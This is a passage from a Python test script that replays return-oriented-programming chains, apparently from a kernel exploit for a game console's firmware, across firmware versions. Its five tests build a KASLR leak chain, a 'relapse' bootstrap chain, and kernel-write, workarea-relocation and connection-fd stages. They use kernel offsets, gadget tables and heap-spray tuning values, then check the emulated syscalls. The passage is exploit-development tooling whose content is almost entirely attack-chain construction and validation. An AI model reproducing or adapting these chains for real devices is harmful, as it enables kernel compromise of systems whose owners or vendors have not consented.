    if result.error and 'max steps' not in result.error and not pivot_fault:
        print(f'    FAIL kaslr_leak: {result.error}')
        print(f'         RIP=0x{result.last_rip:x} RSP=0x{result.last_rsp:x}')
        failed += 1
    else:
        sc_count = len(result.syscalls)
        status = 'PASS' if not pivot_fault else 'PASS (pivot to empty payload — expected)'
        print(f'    {status} kaslr_leak: {result.steps} steps, {sc_count} syscalls, '
              f'{len(result.notifications)} notifs')
        _report_warnings(result, 'kaslr_leak')
        passed += 1

    # Test 2: Relapse bootstrap chain
    from chains.relapse import build_chain_relapse, RELAPSE_OFFSETS
    if fw in RELAPSE_OFFSETS and ko:
        kernel_base = 0xFFFFFFFF90000000
        chain_b = build_chain_relapse(N_BASE, LC_BASE, LK_BASE,
                                       PAYLOAD_DEST + 0x50, kernel_base, ko)
        payload_b = wrap(chain_b, PAYLOAD_DEST)
        result2 = replayer.run_chain(payload_b, PAYLOAD_DEST, 'relapse_bootstrap')
        # Bootstrap enters reload loop that pivots to unloaded chain dest —
        # expected to either hit max_steps or fault during the reload pivot
        reload_fault = (result2.error and result2.steps > 20 and
                        len(result2.syscalls) >= 1)
        if result2.error and 'max steps' not in result2.error and not reload_fault:
            print(f'    FAIL relapse_bootstrap: {result2.error}')
            print(f'         RIP=0x{result2.last_rip:x} RSP=0x{result2.last_rsp:x}')
            failed += 1
        else:
            print(f'    PASS relapse_bootstrap: {result2.steps} steps, '
                  f'{len(result2.syscalls)} syscalls, {len(result2.notifications)} notifs')
            _report_warnings(result2, 'relapse_bootstrap')
            passed += 1
    else:
        print(f'    SKIP relapse_bootstrap (no relapse/kernel offsets)')

    # Test 3: A relapse stage chain (kwrite32)
    if fw in RELAPSE_OFFSETS and ko:
        from chains.relapse_stages import RelapseStageMixin

        class FakeOrch(RelapseStageMixin):
            def __init__(self):
                self.N = N_BASE; self.LC = LC_BASE; self.LK = LK_BASE
                self.kbase = kernel_base
                self.ro = RELAPSE_OFFSETS[fw]
                self.tune = {'waiters':10,'requests':13,'churn_before':32,
                             'churn_after':256,'sprays':64,'worker_blockers':24,
                             'wait_timeout_us':10000}
                self.BUF = BUF; self.CONN_FD_LOC = CONN_FD
                self.SCRATCH = BUF + 0x2000; self.RELOAD_SIZE = 0xC000
                self.CHAIN_A = N_BASE + 0x51000; self.CHAIN_B = N_BASE + 0x8B000
                self._next_dest = 'B'
                self.fw = fw
            def _cur_dest(self):
                return self.CHAIN_B if self._next_dest == 'B' else self.CHAIN_A
            def _other_dest(self):
                return self.CHAIN_A if self._next_dest == 'B' else self.CHAIN_B
            def _new_rop(self, base_off=0x50):
                dest = self._cur_dest()
                return Rop(self.N, self.LC, self.LK, dest + base_off,
                           conn_fd_loc=self.CONN_FD_LOC)
            def _reload_dest(self): return self._other_dest()
            def kaddr(self, rva): return self.kbase + rva

        o = FakeOrch()
        stage = o.stage_done('TEST')
        result3 = replayer.run_chain(wrap(stage, N_BASE + 0x8B000),
                                      N_BASE + 0x8B000, 'stage_done')
        # stage_done ends with exit_thread_clean which calls internal SCENET
        # functions that eventually terminate — a fault after notification+close is OK
        has_notif = len(result3.notifications) > 0
        has_close = 'close' in result3.syscalls
        late_fault = (result3.error and result3.steps > 20 and
                      (has_notif or has_close))
        if result3.error and 'max steps' not in result3.error and not late_fault:
            print(f'    FAIL stage_done: {result3.error}')
            print(f'         RIP=0x{result3.last_rip:x} RSP=0x{result3.last_rsp:x}')
            failed += 1
        else:
            status = 'PASS' if not late_fault else 'PASS (exit after notif+close — expected)'
            print(f'    {status} stage_done: {result3.steps} steps, '
                  f'notif={"yes" if has_notif else "no"}, '
                  f'{len(result3.syscalls)} syscalls')
            _report_warnings(result3, 'stage_done')
            passed += 1

    # Test 4: Relocate workarea stage
    if fw in RELAPSE_OFFSETS and ko:
        o2 = FakeOrch()
        stage_reloc = o2.stage_relocate_workarea(0x20000)
        # Simulate host sending the selected destination after mmap
        # The mmap handler returns 0x900000000, so selected = 0x900004000
        sim_recv = struct.pack('<Q', 0x900004000)
        result4 = replayer.run_chain(wrap(stage_reloc, o2.CHAIN_B),
                                      o2.CHAIN_B, 'relocate_workarea',
                                      sim_recvfrom_data=sim_recv)

        has_mmap = any('mmap' in s for s in result4.syscalls)
        has_write = 'write' in result4.syscalls
        has_recvfrom = 'recvfrom' in result4.syscalls
        reload_fault = (result4.error and result4.steps > 30 and
                        has_mmap and has_write)
        if result4.error and 'max steps' not in result4.error and not reload_fault:
            print(f'    FAIL relocate_workarea: {result4.error}')
            print(f'         RIP=0x{result4.last_rip:x} RSP=0x{result4.last_rsp:x}')
            print(f'         syscalls: {result4.syscalls}')
            for w in result4.arg_warnings:
                print(f'         WARN: {w}')
            failed += 1
        else:
            status = 'PASS' if not reload_fault else 'PASS (reload pivot — expected)'
            print(f'    {status} relocate_workarea: {result4.steps} steps, '
                  f'mmap={"yes" if has_mmap else "NO"}, '
                  f'write={"yes" if has_write else "NO"}, '
                  f'recvfrom={"yes" if has_recvfrom else "NO"}')
            _report_warnings(result4, 'relocate_workarea')
            if not has_mmap:
                all_warnings.append('relocate_workarea: mmap never called')
            if not has_write:
                all_warnings.append('relocate_workarea: write (tcp_send) never called')
            passed += 1

    # Test 5: Copy conn_fd stage
    if fw in RELAPSE_OFFSETS and ko:
        o3 = FakeOrch()
        new_fd_loc = 0x900003000
        stage_fd = o3.stage_copy_conn_fd(new_fd_loc)
        result5 = replayer.run_chain(wrap(stage_fd, o3.CHAIN_B),
                                      o3.CHAIN_B, 'copy_conn_fd')
        has_memcpy = 'plt_memcpy' in result5.plt_calls
        has_write5 = 'write' in result5.syscalls
        reload_fault5 = (result5.error and result5.steps > 15 and
                         has_memcpy and has_write5)
        if result5.error and 'max steps' not in result5.error and not reload_fault5:
            print(f'    FAIL copy_conn_fd: {result5.error}')
            print(f'         RIP=0x{result5.last_rip:x} RSP=0x{result5.last_rsp:x}')
            for w in result5.arg_warnings:
                print(f'         WARN: {w}')
            failed += 1
        else:
            status = 'PASS' if not reload_fault5 else 'PASS (reload pivot — expected)'
            print(f'    {status} copy_conn_fd: {result5.steps} steps, '
                  f'memcpy={"yes" if has_memcpy else "NO"}, '
                  f'write={"yes" if has_write5 else "NO"}')
            _report_warnings(result5, 'copy_conn_fd')
            passed += 1

    warn_count = len(all_warnings)
    status = 'PASS' if failed == 0 and warn_count == 0 else \
             'WARN' if failed == 0 else 'FAIL'
    extra = f', {warn_count} warnings' if warn_count else ''
    print(f'  {fw}: {status} ({passed} passed, {failed} failed{extra})')
    return failed == 0 and warn_count == 0


def main():
    versions = sys.argv[1:] if len(sys.argv) > 1 else sorted(
        SCENET.keys(), key=lambda v: [int(x) for x in v.split('.')])

    print(f'ROP Chain Replay Test — {len(versions)} firmware version(s)')
    print('=' * 50)

    results = {}
    for fw in versions:
        if fw not in SCENET:
            print(f'\n  {fw}: no SCENET offsets, skipping')
            continue
        if fw not in LC_GADGETS:
            print(f'\n  {fw}: no LC_GADGETS offsets, skipping')
            continue
        result = test_firmware(fw, verbose=('-v' in sys.argv))
        if result is not None:
            results[fw] = result

    print(f'\n{"=" * 50}')
    ok = sum(1 for v in results.values() if v)
    fail = sum(1 for v in results.values() if not v)
    print(f'TOTAL: {ok} passed, {fail} failed out of {len(results)} replayed')
    if fail:
        print(f'FAILED: {[fw for fw, v in results.items() if not v]}')
    return 0 if fail == 0 else 1


if __name__ == '__main__':
    sys.exit(main())
